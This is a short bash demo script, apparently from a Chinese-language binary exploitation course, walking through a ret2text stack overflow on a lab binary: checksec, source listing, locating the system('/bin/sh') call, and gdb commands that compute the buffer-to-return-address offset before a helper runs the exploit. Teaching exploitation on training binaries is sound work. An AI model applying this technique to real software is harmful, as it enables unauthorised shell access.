#!/usr/bin/env bash
source "$(dirname "${BASH_SOURCE[0]}")/common.sh"

DIR="$CH/basic/ret2text"
cd "$DIR"
BIN="./ret2text"

_title "1. ret2text：跳到已有的 system(\"/bin/sh\") 代码"

_cmd "checksec --file=$BIN"
checksec --file="$BIN" 2>&1
_pause

_cmd "cat ret2text.c"
cat ret2text.c
_pause

_cmd "objdump -d -M intel $BIN | grep -B2 -A1 \"call.*system@plt\""
objdump -d -M intel "$BIN" | grep -B2 -A1 "call.*system@plt"
_pause

_cmd "gdb：在 gets@plt 处下断点，计算 buf 到返回地址的偏移"
/usr/bin/gdb -nx -q -batch "$BIN" \
  -ex 'set pagination off' \
  -ex "b 'gets@plt'" \
  -ex 'run' \
  -ex 'p/x $ebp' \
  -ex 'p/x *(unsigned int*)($esp+4)' \
  -ex 'p/x $ebp - *(unsigned int*)($esp+4)' 2>&1
_pause

_run_exp "$DIR" 1
_pause
